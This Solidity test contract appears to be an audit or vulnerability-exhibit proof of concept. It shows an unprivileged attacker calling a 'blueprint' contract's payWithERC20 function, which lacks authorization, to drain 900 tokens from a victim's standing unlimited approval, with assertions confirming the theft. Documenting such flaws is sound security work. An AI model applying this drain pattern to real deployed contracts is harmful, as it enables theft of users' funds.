// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal admin setup: enable payment token and set a normal cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and grants a standing approval for convenience.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim performs a normal paid operation (uses part of the approval).
        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "server", address(mockToken)
        );

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unprivileged attacker directly invokes payWithERC20 to sweep the victim's
        // standing approval. No caller/fromAddress authorization exists.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), victimBefore, victim, attacker);

        uint256 victimLoss = victimBefore - mockToken.balanceOf(victim);
        uint256 attackerGain = mockToken.balanceOf(attacker) - attackerBefore;

        _impact("fund_loss", victimLoss);
        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", attackerGain);
        _impact("cond_victim_extra_approval", 1);

        assertEq(victimLoss, 900e18, "victim was not drained");
        assertEq(attackerGain, 900e18, "attacker did not receive funds");
    }
}
